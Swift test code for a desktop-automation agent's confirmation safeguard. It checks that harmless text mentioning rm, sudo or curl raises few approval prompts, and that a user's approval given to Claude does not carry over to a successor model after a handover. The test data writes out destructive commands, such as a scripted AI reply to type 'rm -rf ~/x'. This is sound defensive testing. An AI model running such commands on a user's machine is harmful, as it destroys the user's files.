        func k(_ key: String, _ m: [KeyModifier] = [], _ n: Int = 1) -> Action {
            .key([KeyCombo(modifiers: m, key: key, repeatCount: n)])
        }

        let cases: [(String, (String, String), [Action])] = [
            ("F01", code, ["# rm old files\n", "import os\n", "# do not use sudo here\n", "def clean():\n", "    # curl is slow\n", "    os.remove('a')\n", "clean()\n"].map(Action.type)),
            ("F02", code, ["def setup():\n", "    \"\"\"Install.\n", "    Run sudo apt install foo first.\n", "    Then restart.\n", "    Then log in.\n", "    Done.\n", "    \"\"\"\n", "    return 1\n"].map(Action.type)),
            ("F03", code, ["#!/bin/bash\n", "set -e\n", "sudo apt update\n", "echo gotowe\n", "rm -rf build\n", "echo ok\n"].map(Action.type)),
            ("F04", code, ["# Instalacja\n", "```bash\n", "sudo apt install foo\n", "```\n", "Potem uruchom program.\n", "I gotowe.\n"].map(Action.type)),
            ("F05", code, ["| komenda | opis |\n", "| --- | --- |\n", "| rm | usuwa plik |\n", "| rm -r | usuwa folder |\n", "| ls | lista |\n", "| cat | pokazuje |\n", "\n", "Koniec.\n"].map(Action.type)),
            ("F06", notes, ["1. Otwórz terminal\n", "2. Wpisz sudo apt update\n", "3. Poczekaj\n", "4. Usuń stare pliki przez rm\n", "5. Gotowe\n"].map(Action.type)),
            ("F07", notes, ["Monitor 27\" na biurko\n", "rm to komenda usuwania\n", "grep -r szuka w folderach\n", "sudo daje prawa admina\n", "Kupić kabel\n", "Zapłacić fakturę\n", "Zadzwonić\n"].map(Action.type)),
            ("F08", notes, ["Lata '90 w muzyce\n", "sudo apt update opis\n", "Kupić kabel\n", "Zapłacić fakturę\n"].map(Action.type)),
            ("F09", notes, [.type("komenda rm usuwa plik"), k("left", [], 4), k("delete"), k("end"), k("return"), .type("dalej"), k("return")]),
            ("F10", code, [.type("// curl zwraca json"), k("s", [.command]), k("return"), .type("let a = 1"), k("return")]),
            ("F11", code, [.type("// rm: remove item"), click, k("return"), .type("let a = 1\n")]),
            ("F12", safari, [.type("curl tutorial"), k("down"), k("return")]),
            ("F13", safari, [.type("Łódź-Fabryczna rozkład"), k("down"), k("return")]),
            ("F14", safari, [.type("loty rzym -ryanair"), k("down"), k("return")]),
            ("F15", safari, [.type("Jan\tKowalski\tjan@example.com\t"), k("tab"), .type("ul. Prosta 1"), k("return")]),
            ("F16", safari, [.type("Cześć, sprawdź rm i sudo"), k("left", [], 2), k("end"), k("return")]),
            ("F17", ("Numbers", "com.apple.iWork.Numbers"), [.type("Q1\t100\tQ2\t200\n"), k("down"), .type("-100"), k("return"), .type("=SUM(A1:A3)"), k("return")]),
            ("F18", code, [.type("const rm = require('fs').rm"), k("right"), k("return"), .type("rm(path)\n")]),
            ("F19", ("Mail", "com.apple.mail"), ["Cześć,\n", "powiedział \"uruchom sudo apt update\" i tyle.\n", "Pozdrawiam\n"].map(Action.type)),
            ("F20", code, [.type(String(repeating: "let rm = list.first // sudo not needed, curl neither\n", count: 40)), k("return"), .type("x\n")]),
            ("F21", notes, [.type("lista -f oraz rm"), k("z", [.command]), .type("nowa linia"), k("return"), .type("druga"), k("return")]),
            ("F22", code, ["steps:\n", "  - run: |\n", "      sudo apt-get install -y jq\n", "      echo ok\n", "      npm ci\n"].map(Action.type)),
            ("F23", code, ["const a = b ||\n", "  c;\n", "// rm dir\n", "const s = `x` // -r flag\n"].map(Action.type)),
            ("F24", code, ["fn f<'a>(s: &'a str) {\n", "// sudo cargo is wrong\n", "let x = 1;\n", "let y = 2;\n", "}\n"].map(Action.type)),
        ]

        var totalPrompts = 0
        var breakdown: [String] = []
        for (name, app, actions) in cases {
            var state = FakeState()
            state.appName = app.0
            state.bundleID = app.1
            let elem = AXUIElementCreateApplication(4242)
            state.field = ActuationAX.FocusedField(element: elem, role: "AXTextArea", security: .notSecure)
            let rig = try makeRig(state: state, approve: true)
            defer { rig.cleanup() }
            rig.resolver.axElements[1] = elem
            for action in actions {
                rig.executor.enqueue(action)
                await rig.executor.drain()
            }
            totalPrompts += rig.delegate.prompts.count
            if !rig.delegate.prompts.isEmpty { breakdown.append("\(name)=\(rig.delegate.prompts.count)") }
        }

        // F25: command palette after comment with `sudo`
        do {
            var state = FakeState()
            state.appName = code.0
            state.bundleID = code.1
            state.field = ActuationAX.FocusedField(element: AXUIElementCreateApplication(4242), role: "AXTextArea", security: .notSecure)
            let rig = try makeRig(state: state, approve: true)
            defer { rig.cleanup() }
            rig.executor.enqueue(.type("# never sudo"))
            await rig.executor.drain()
            rig.executor.enqueue(k("p", [.command, .shift]))
            await rig.executor.drain()
            rig.box.value.field = ActuationAX.FocusedField(element: AXUIElementCreateApplication(99), role: "AXTextField", security: .notSecure)
            rig.executor.enqueue(.type("Format Document"))
            rig.executor.enqueue(k("return"))
            await rig.executor.drain()
            totalPrompts += rig.delegate.prompts.count
            if !rig.delegate.prompts.isEmpty { breakdown.append("F25=\(rig.delegate.prompts.count)") }
        }

        print("AUDIT_FATIGUE_25=\(totalPrompts) (\(breakdown.joined(separator: ", ")))")
        XCTAssertLessThanOrEqual(totalPrompts, 19, "25 fatigue tasks prompted \(totalPrompts) times (\(breakdown.joined(separator: ", ")))")
    }

    // MARK: Another AI takes over

    private final class ScriptedSession: ClaudeSessioning {
        var eventHandler: ((ClaudeEvent) -> Void)?
        var terminationHandler: ((String?) -> Void)?
        var isRunning = false
        var sent: [String] = []
        func start() throws { isRunning = true }
        func send(text: String, imageJPEG: Data?, priority: MessagePriority?) throws { sent.append(text) }
        func interrupt() {}
        func restart(config: ClaudeLaunchConfig?) throws { isRunning = true }
        func shutdown() { isRunning = false }
        func reply(_ text: String) {
            eventHandler?(.messageStart)
            eventHandler?(.textDelta(text))
            eventHandler?(.messageStop)
            eventHandler?(.result(TurnResult(isError: false, subtype: "success")))
        }
    }

    private final class ChangingScreen: Perceiving {
        private var looks = 0
        func observe(includeScreenshot: Bool) async -> ScreenObservation {
            looks += 1
            let elements = (1...15).map {
                UIElementInfo(id: $0, role: "AXButton", label: "Btn \($0) \(looks)", frame: CGRect(x: 10, y: CGFloat($0 * 20), width: 60, height: 20))
            }
            return ScreenObservation(appName: "Code", pid: 4242, windowTitle: "W\(looks)", canvas: .unknown, elements: elements,
                                     screenshotJPEG: nil, accessibilityAvailable: true, screenRecordingAvailable: false)
        }
    }

    private final class AgreeingUI: AgentUI {
        var prompts: [String] = []
        var offers = 0
        func agentPhaseChanged(_ phase: AgentPhase) {}
        func agentActivity(_ text: String?) {}
        func agentSaid(_ text: String) {}
        func agentError(_ text: String) {}
        func agentConfirm(_ question: String) async -> Bool {
            prompts.append(question)
            return true
        }
        func agentMetrics(_ metrics: TurnMetrics) {}
        func agentTaskStarted(_ instruction: String) {}
        func agentAskHandover(_ offer: HandoverOffer) async -> HandoverChoice {
            offers += 1
            return .thisTaskOnly
        }
    }

    private func wait(for what: String, _ condition: () -> Bool) async {
        let deadline = Date().addingTimeInterval(20)
        while !condition() {
            if Date() > deadline { return XCTFail("timed out: \(what)") }
            try? await Task.sleep(for: .milliseconds(5))
        }
    }

    /// A yes to Claude's dangerous line is no yes to the AI that takes over: its Return asks again.
    func testAYesGivenToOneAIIsNoYesToTheNext() async throws {
        L10n.setSelection(.english)
        defer { L10n.setSelection(.system) }
        let rig = try makeRig(approve: true)
        defer { rig.cleanup() }
        let session = ScriptedSession(), ui = AgreeingUI()
        var override: String?
        let next = HandoverSuccessor(providerID: "openai", modelID: "openai/gpt-5.4", providerName: "OpenAI", modelDisplayName: "gpt-5.4")
        let agent = AgentController(session: session, perception: ChangingScreen(), executor: rig.executor, ui: ui, settings: {
            AgentSettings(model: override ?? "sonnet", screenshotPolicy: .never, settleDelayMs: 0,
                          connection: ConnectionIdentity(provider: override == nil ? "claude" : "openai"))
        })
        agent.handoverConfiguredModelID = { "sonnet" }
        agent.onHandoverModelOverrideChanged = { override = $0 }
        agent.handoverPolicy = { _ in HandoverPolicy(mode: .ask, successor: next) }
        agent.handoverSuccessorIdentity = { _ in
            HandoverIdentity(modelID: "openai/gpt-5.4", connection: ConnectionIdentity(provider: "openai"), accountMark: .none)
        }

        agent.submit("clean the folder", source: .typed)
        await wait(for: "the first message") { session.sent.count == 1 }
        session.reply("type \"rm -rf ~/x\"\n")
        await wait(for: "the next turn") { session.sent.count == 2 }
        XCTAssertEqual(ui.prompts.count, 1)
        session.eventHandler?(.result(TurnResult(isError: true, subtype: "error", text: "limit",
                                                 errorKind: .planLimit(resetsAt: Date().addingTimeInterval(3600)))))
        await wait(for: "the successor") { session.sent.count == 3 }
        XCTAssertEqual(ui.offers, 1)
        session.reply("key return\n")
        await wait(for: "the Return") { rig.input.keys.count >= 1 || ui.prompts.count >= 2 }
        XCTAssertEqual(ui.prompts.count, 2, "the earlier yes was Claude's")
        agent.stop()
    }
}
